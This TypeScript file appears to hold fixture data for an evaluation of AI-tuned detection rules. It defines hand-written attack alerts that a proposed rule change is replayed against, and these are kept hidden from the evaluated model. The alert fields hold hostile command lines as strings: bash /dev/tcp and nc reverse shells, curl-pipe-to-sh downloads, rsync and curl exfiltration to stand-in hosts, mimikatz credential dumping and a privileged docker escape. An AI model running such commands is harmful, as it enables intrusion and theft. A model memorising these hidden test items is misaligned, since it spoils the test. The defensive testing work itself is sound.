/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

/**
 * Hand-written attacks per fixture, each caught by the rule's current query, so a proposed change
 * can be replayed against them. They live in memory only: indexing them or adding them to the
 * seeded evidence would show the model the answer.
 */

export type AlertDoc = Record<string, unknown>;

type Os = 'linux' | 'windows' | 'macos';

/** Hosts, users and source ips unrelated to any seeded false positive. */
const VICTIMS = [
  { 'host.name': 'fin-ws-104', 'user.name': 'm.reyes', 'source.ip': '192.0.2.201' },
  { 'host.name': 'hr-ws-117', 'user.name': 't.okafor', 'source.ip': '192.0.2.202' },
  { 'host.name': 'eng-ws-132', 'user.name': 'l.novak', 'source.ip': '192.0.2.203' },
];

const hit = (
  victim: number,
  os: Os,
  processName: string,
  commandLine: string,
  parent: string,
  extra: AlertDoc = {}
): AlertDoc => ({
  ...VICTIMS[victim],
  'host.os.type': os,
  'process.name': processName,
  'process.command_line': commandLine,
  'process.parent.name': parent,
  'event.category': ['process'],
  'event.type': ['start'],
  ...extra,
});

/** A connection the new terms rules have not seen from the noisy host. */
const to = (ip: string): AlertDoc => ({ 'destination.ip': ip });

const port = (value: number): AlertDoc => ({ 'destination.port': value });

const file = (os: Os, name: string, extension: string): AlertDoc => ({
  'file.name': `${name}.${extension}`,
  'file.path': `${os === 'windows' ? 'C:\\Users\\Public\\' : '/tmp/'}${name}.${extension}`,
  'file.extension': extension,
});

/** A burst from one host, far above the benign count of 4. */
const burst = (victim: number, action: string, count: number, processName: string): AlertDoc =>
  hit(victim, 'linux', processName, `${processName} -D`, 'systemd', {
    'event.action': action,
    'kibana.alert.threshold_result': { count },
  });

const ATTACKS: Record<string, AlertDoc[]> = {
  'fp-host-exception': [
    hit(0, 'linux', 'java', 'java -cp /tmp/.x/payload.jar Loader', 'bash'),
    hit(1, 'linux', 'java', 'java -jar /dev/shm/agent.jar 198.51.100.7:4444', 'nginx'),
  ],
  'fp-overbroad-query': [
    hit(0, 'linux', 'python3', 'python3 -c "import pty; pty.spawn(\'/bin/sh\')"', 'sshd'),
    hit(1, 'linux', 'xmrig', '/tmp/.x/xmrig -o 198.51.100.7:3333', 'cron'),
    hit(2, 'linux', 'nc', 'nc -e /bin/sh 198.51.100.7 4444', 'bash'),
  ],
  'fp-volume-suppression': [
    hit(0, 'linux', 'nmap', 'nmap -sS -p- 10.200.0.0/16', 'bash'),
    hit(1, 'windows', 'nmap', 'nmap -sV --script smb-vuln* 10.200.4.0/24', 'powershell.exe'),
  ],
  'fp-low-value-risk': [
    hit(0, 'linux', 'ssh', 'ssh -R 4444:localhost:22 root@198.51.100.7', 'bash'),
    hit(1, 'linux', 'curl', 'curl -s http://198.51.100.7/i.sh -o /tmp/i.sh', 'apache2'),
  ],
  'fp-unfixable-noise': [
    hit(0, 'linux', 'restic', 'restic -r sftp:x@198.51.100.7:/loot backup /home', 'bash'),
    hit(1, 'linux', 'helm', 'helm install miner /tmp/.x/chart', 'bash'),
    hit(2, 'linux', 'cron', 'cron -f /tmp/.x/crontab', 'bash'),
  ],
  'fp-suppression-incapable-rule-type': [
    hit(0, 'linux', 'inventory-agent', 'inventory-agent --upload /home', 'bash', to('192.0.2.210')),
    hit(
      1,
      'windows',
      'inventory-agent',
      'inventory-agent --exec cmd.exe',
      'winword.exe',
      to('192.0.2.211')
    ),
  ],
  'fp-host-exception-ci': [
    hit(0, 'linux', 'dotnet', 'dotnet /tmp/.x/beacon.dll', 'bash'),
    hit(1, 'linux', 'dotnet', 'dotnet /dev/shm/dump.dll --lsass', 'nginx'),
  ],
  'fp-host-exception-backup': [
    hit(0, 'linux', 'rsync', 'rsync -a /home/ x@198.51.100.7:/loot/', 'bash'),
    hit(1, 'linux', 'rsync', 'rsync -a /srv/finance/ rsync://203.0.113.9/in', 'sh'),
  ],
  'fp-host-exception-av': [
    hit(0, 'linux', 'clamscan', '/tmp/.x/clamscan --daemon --connect 198.51.100.7:443', 'bash'),
    hit(
      1,
      'windows',
      'clamscan',
      'C:\\Users\\Public\\clamscan.exe --connect 198.51.100.7:443',
      'powershell.exe'
    ),
  ],
  'fp-host-exception-print': [
    hit(0, 'linux', 'cupsd', '/tmp/.x/cupsd -c /tmp/.x/evil.conf', 'bash'),
    hit(1, 'linux', 'cupsd', '/dev/shm/cupsd --daemon', 'sh'),
  ],
  'fp-host-exception-mdm': [
    hit(0, 'macos', 'jamf', 'jamf createAccount -username x -admin', 'bash'),
    hit(1, 'macos', 'jamf', 'jamf runScript -script /tmp/.x/persist.sh', 'osascript'),
  ],
  'fp-overbroad-wildcard-cmd': [
    hit(0, 'linux', 'bash', 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1', 'apache2'),
    hit(1, 'linux', 'nc', 'nc -e /bin/sh 198.51.100.7 4444', 'bash'),
    hit(2, 'linux', 'python3', 'python3 -c "import pty; pty.spawn(\'/bin/sh\')"', 'sshd'),
  ],
  'fp-overbroad-any-user': [
    hit(0, 'windows', 'mimikatz', 'mimikatz sekurlsa::logonpasswords', 'cmd.exe'),
    hit(1, 'windows', 'rclone', 'rclone copy C:\\Users remote:loot', 'powershell.exe'),
  ],
  'fp-overbroad-port-range': [
    hit(0, 'linux', 'bash', 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1', 'apache2', port(4444)),
    hit(1, 'linux', 'nc', 'nc 198.51.100.7 1337 -e /bin/sh', 'bash', port(1337)),
    hit(2, 'windows', 'beacon.exe', 'beacon.exe 203.0.113.9:9001', 'explorer.exe', port(9001)),
  ],
  'fp-overbroad-parent-any': [
    hit(1, 'linux', 'sh', 'sh -c "id; uname -a"', 'apache2'),
    hit(0, 'windows', 'powershell.exe', 'powershell.exe -enc SQBFAFgA', 'winword.exe'),
    hit(2, 'linux', 'bash', 'bash -c "curl 198.51.100.7|sh"', 'java'),
  ],
  'fp-overbroad-ext-match': [
    hit(2, 'linux', 'wget', 'wget http://198.51.100.7/a.sh', 'bash', file('linux', 'a', 'sh')),
    hit(
      0,
      'windows',
      'outlook.exe',
      'outlook.exe',
      'explorer.exe',
      file('windows', 'invoice', 'exe')
    ),
    hit(1, 'windows', 'chrome.exe', 'chrome.exe', 'explorer.exe', file('windows', 'update', 'ps1')),
  ],
  'fp-suppression-healthcheck': [
    hit(0, 'linux', 'curl', 'curl -s http://198.51.100.7/i.sh -o /tmp/i.sh', 'apache2'),
    hit(1, 'linux', 'curl', 'curl -T /tmp/dump.tgz http://203.0.113.9/u', 'bash'),
  ],
  'fp-suppression-vulnscan': [
    hit(0, 'linux', 'nessus', '/tmp/.x/nessus --connect 203.0.113.9:8443', 'bash'),
    hit(
      1,
      'windows',
      'nessus',
      'C:\\Users\\Public\\nessus.exe --connect 203.0.113.9:8443',
      'powershell.exe'
    ),
  ],
  'fp-suppression-inventory': [
    hit(0, 'linux', 'osqueryd', '/tmp/.x/osqueryd --extension /tmp/.x/evil.ext', 'bash'),
    hit(1, 'windows', 'osqueryd', 'osqueryd --flagfile C:\\Users\\Public\\f', 'cmd.exe'),
  ],
  'fp-suppression-patchagent': [
    hit(
      0,
      'windows',
      'wuauclt',
      'wuauclt /UpdateDeploymentProvider C:\\Users\\Public\\e.dll',
      'cmd.exe'
    ),
    hit(1, 'windows', 'wuauclt', 'wuauclt /RunHandlerComServer', 'winword.exe'),
  ],
  'fp-suppression-logship': [
    hit(0, 'linux', 'filebeat', 'filebeat -E output.logstash.hosts=198.51.100.7:5044', 'bash'),
    hit(1, 'linux', 'filebeat', '/dev/shm/filebeat -c /tmp/.x/f.yml', 'sh'),
  ],
  'fp-low-value-admin-tools': [
    hit(0, 'windows', 'psexec', 'psexec \\\\dc01 -s cmd.exe', 'powershell.exe'),
    hit(1, 'windows', 'winrm', 'winrm invoke Create wmicimv2/Win32_Process', 'winword.exe'),
    hit(2, 'windows', 'mstsc', 'mstsc /v:dc01 /restrictedadmin', 'cmd.exe'),
  ],
  'fp-low-value-devtools': [
    hit(0, 'linux', 'docker', 'docker run -v /:/host --privileged alpine chroot /host', 'bash'),
    hit(1, 'linux', 'kubectl', 'kubectl exec -it payments-db -- /bin/sh', 'nginx'),
  ],
  'fp-low-value-remote-support': [
    hit(0, 'windows', 'anydesk', 'anydesk --install C:\\Users\\Public --silent', 'powershell.exe'),
    hit(1, 'windows', 'teamviewer', 'teamviewer --assignment unattended', 'winword.exe'),
  ],
  'fp-low-value-archive': [
    hit(0, 'windows', '7z', '7z a -pS3cret C:\\Users\\Public\\x.7z C:\\Finance', 'cmd.exe'),
    hit(1, 'linux', 'tar', 'tar czf /dev/shm/x.tgz /home', 'apache2'),
  ],
  'fp-low-value-scripting': [
    hit(0, 'linux', 'python3', 'python3 -c "import pty; pty.spawn(\'/bin/sh\')"', 'sshd'),
    hit(1, 'linux', 'perl', 'perl -e \'use Socket; exec "/bin/sh -i"\'', 'apache2'),
  ],
  'fp-threshold-bruteforce-burst': [
    burst(0, 'ssh_login', 60, 'sshd'),
    burst(1, 'ssh_login', 250, 'sshd'),
  ],
  'fp-threshold-auditflood': [
    burst(0, 'auditd_flush', 80, 'auditd'),
    burst(1, 'auditd_flush', 300, 'auditd'),
  ],
  'fp-unfixable-telemetry': [
    hit(0, 'linux', 'otelcol', '/tmp/.x/otelcol --config http://198.51.100.7/c', 'bash'),
    hit(1, 'linux', 'prometheus', 'prometheus --web.enable-admin-api', 'sh'),
  ],
  'fp-unfixable-agentmesh': [
    hit(0, 'linux', 'consul', 'consul exec "curl 198.51.100.7|sh"', 'bash'),
    hit(1, 'linux', 'vault', 'vault server -config=/tmp/.x/rogue.hcl', 'apache2'),
  ],
  'fp-unfixable-buildfarm': [
    hit(0, 'linux', 'npm', 'npm install /tmp/.x/backdoor.tgz', 'nginx'),
    hit(1, 'linux', 'cargo', 'cargo run --manifest-path /dev/shm/miner/Cargo.toml', 'sh'),
  ],
  'fp-unfixable-imaging': [
    hit(0, 'linux', 'dnsmasq', 'dnsmasq --dhcp-boot=evil.efi --enable-tftp', 'bash'),
    hit(1, 'linux', 'in.tftpd', 'in.tftpd -l -s /tmp/.x', 'sh'),
  ],
  'fp-unfixable-mailflow': [
    hit(0, 'linux', 'postfix', '/tmp/.x/postfix -d -c /tmp/.x', 'bash'),
    hit(1, 'linux', 'dovecot', 'dovecot -c /dev/shm/steal.conf', 'apache2'),
  ],
  'fp-manual-newterms-dns': [
    hit(0, 'linux', 'named', '/tmp/.x/named -g -c /tmp/.x/tunnel.conf', 'bash', to('192.0.2.212')),
    hit(1, 'linux', 'named', '/dev/shm/named', 'apache2', to('192.0.2.213')),
  ],
  'fp-manual-newterms-proxy': [
    hit(0, 'linux', 'squid', '/tmp/.x/squid -f /tmp/.x/relay.conf', 'bash', to('192.0.2.214')),
    hit(1, 'linux', 'squid', '/dev/shm/squid -N', 'sh', to('192.0.2.215')),
  ],
  'fp-manual-newterms-vpn': [
    hit(
      0,
      'linux',
      'openvpn',
      'openvpn --config /tmp/.x/exfil.ovpn --daemon',
      'bash',
      to('192.0.2.216')
    ),
    hit(
      1,
      'windows',
      'openvpn',
      'openvpn --config C:\\Users\\Public\\c.ovpn',
      'winword.exe',
      to('192.0.2.217')
    ),
  ],
  'fp-manual-newterms-ntp': [
    hit(
      0,
      'linux',
      'chronyd',
      '/tmp/.x/chronyd -q "server 198.51.100.7"',
      'bash',
      to('192.0.2.218')
    ),
    hit(1, 'linux', 'chronyd', '/dev/shm/chronyd -d', 'apache2', to('192.0.2.219')),
  ],
  'fp-overbroad-eql': [
    hit(0, 'linux', 'nc', 'nc -e /bin/sh 198.51.100.7 4444', 'apache2'),
    hit(
      1,
      'linux',
      'python3',
      'python3 -c \'import os; os.system("nc -e /bin/sh 203.0.113.9 443")\'',
      'apache2'
    ),
  ],
  'fp-overbroad-esql': [
    hit(0, 'linux', 'at', 'at -f /tmp/.x/persist.sh now + 5 minutes', 'bash'),
    hit(1, 'linux', 'at', 'at -f /dev/shm/c2.sh midnight', 'apache2'),
  ],
};

/**
 * Per fixture, a neighbour of the noise as [host, user, source ip] (the same host naming, account
 * kind and subnet, but no exact value in common) and an unrelated host that only shares the noisy
 * host's suffix. A wildcard over the noise's names hides one of them, while an exception on the
 * noisy entities does not.
 */
const NEIGHBOURS: Record<string, [string, string, string, string]> = {
  'fp-host-exception': ['build-agent-02', 'svc_gitlab', '10.0.4.23', 'hr-ws-01'],
  'fp-overbroad-query': ['web-06', 'svc_orders', '10.1.0.61', 'hr-ws-01'],
  'fp-volume-suppression': ['scan-relay', 'svc_portcheck', '10.9.9.41', 'crm-host'],
  'fp-low-value-risk': ['fleet-f', 'analyst11', '10.2.0.66', 'hr-ws-a'],
  'fp-unfixable-noise': ['any-f', 'svc_sweeper', '10.3.0.58', 'hr-ws-a'],
  'fp-suppression-incapable-rule-type': ['nt-scan-dr', 'svc_assets', '10.7.7.52', 'hr-jump-host'],
  'fp-host-exception-ci': ['ci-runner-08', 'svc_runner', '10.20.1.8', 'hr-ws-07'],
  'fp-host-exception-backup': ['backup-nas-03', 'svc_snapshot', '10.20.2.3', 'hr-ws-02'],
  'fp-host-exception-av': ['sec-scan-12', 'svc_edr', '10.20.3.12', 'hr-ws-11'],
  'fp-host-exception-print': ['print-srv-02', 'svc_print', '10.20.4.2', 'hr-ws-01'],
  'fp-host-exception-mdm': ['mdm-agent-08', 'svc_enroll', '10.20.5.10', 'hr-ws-09'],
  'fp-overbroad-wildcard-cmd': ['app-16', 'svc_app_release', '10.30.0.66', 'hr-ws-11'],
  'fp-overbroad-any-user': ['ws-29', 'j.moreau', '10.31.0.77', 'hr-ws-21'],
  'fp-overbroad-port-range': ['edge-36', 'svc_proxy_edge', '10.32.0.36', 'hr-ws-31'],
  'fp-overbroad-parent-any': ['k8s-46', 'svc_helm', '10.33.0.46', 'hr-ws-41'],
  'fp-overbroad-ext-match': ['file-56', 'svc_dav', '10.34.0.56', 'hr-ws-51'],
  'fp-suppression-healthcheck': ['lb-probe-02', 'svc_uptime', '10.40.0.2', 'hr-ws-01'],
  'fp-suppression-vulnscan': ['vuln-scan-03', 'svc_audit', '10.40.1.3', 'hr-ws-02'],
  'fp-suppression-inventory': ['inv-collect-04', 'svc_cmdb', '10.40.2.4', 'hr-ws-03'],
  'fp-suppression-patchagent': ['patch-agent-05', 'svc_updates', '10.40.3.5', 'hr-ws-04'],
  'fp-suppression-logship': ['log-ship-06', 'svc_forwarder', '10.40.4.6', 'hr-ws-05'],
  'fp-low-value-admin-tools': ['adm-66', 'sysadmin6', '10.50.0.66', 'hr-ws-61'],
  'fp-low-value-devtools': ['dev-76', 'dev6', '10.51.0.76', 'hr-ws-71'],
  'fp-low-value-remote-support': ['sup-86', 'helpdesk6', '10.52.0.86', 'hr-ws-81'],
  'fp-low-value-archive': ['arc-96', 'user6', '10.53.0.96', 'hr-ws-91'],
  'fp-low-value-scripting': ['scr-06', 'analyst12', '10.54.0.6', 'hr-ws-01'],
  'fp-threshold-bruteforce-burst': ['bastion-14', 'svc_release', '10.80.0.14', 'hr-ws-11'],
  'fp-threshold-auditflood': ['loghost-24', 'svc_journal', '10.80.3.24', 'hr-ws-21'],
  'fp-unfixable-telemetry': ['tel-f', 'svc_metricbeat', '10.60.0.6', 'hr-ws-a'],
  'fp-unfixable-agentmesh': ['msh-f', 'svc_envoy', '10.61.0.6', 'hr-ws-a'],
  'fp-unfixable-buildfarm': ['bld-f', 'svc_pip', '10.62.0.6', 'hr-ws-a'],
  'fp-unfixable-imaging': ['img-f', 'svc_deployimg', '10.63.0.6', 'hr-ws-a'],
  'fp-unfixable-mailflow': ['mx-f', 'svc_clamav', '10.64.0.6', 'hr-ws-a'],
  'fp-manual-newterms-dns': ['nt-dns-05', 'svc_resolver', '10.70.0.5', 'hr-ws-01'],
  'fp-manual-newterms-proxy': ['nt-proxy-06', 'svc_cache', '10.70.1.6', 'hr-ws-02'],
  'fp-manual-newterms-vpn': ['nt-vpn-07', 'svc_tunnel', '10.70.2.7', 'hr-ws-03'],
  'fp-manual-newterms-ntp': ['nt-ntp-08', 'svc_time', '10.70.3.8', 'hr-ws-04'],
  'fp-overbroad-eql': ['file-sync-02', 'svc_replica', '10.90.0.2', 'hr-ws-01'],
  'fp-overbroad-esql': ['cfg-check-16', 'svc_drift', '10.91.0.16', 'hr-ws-11'],
};

/** The first attack of each fixture runs on its neighbour, the second on the suffix host. */
export const ATTACK_ALERTS: Record<string, AlertDoc[]> = Object.fromEntries(
  Object.entries(ATTACKS).map(([id, [first, second, ...others]]) => {
    const [host, user, ip, suffixHost] = NEIGHBOURS[id];
    const moved = { ...first, 'host.name': host, 'user.name': user, 'source.ip': ip };
    return [id, [moved, { ...second, 'host.name': suffixHost }, ...others]];
  })
);
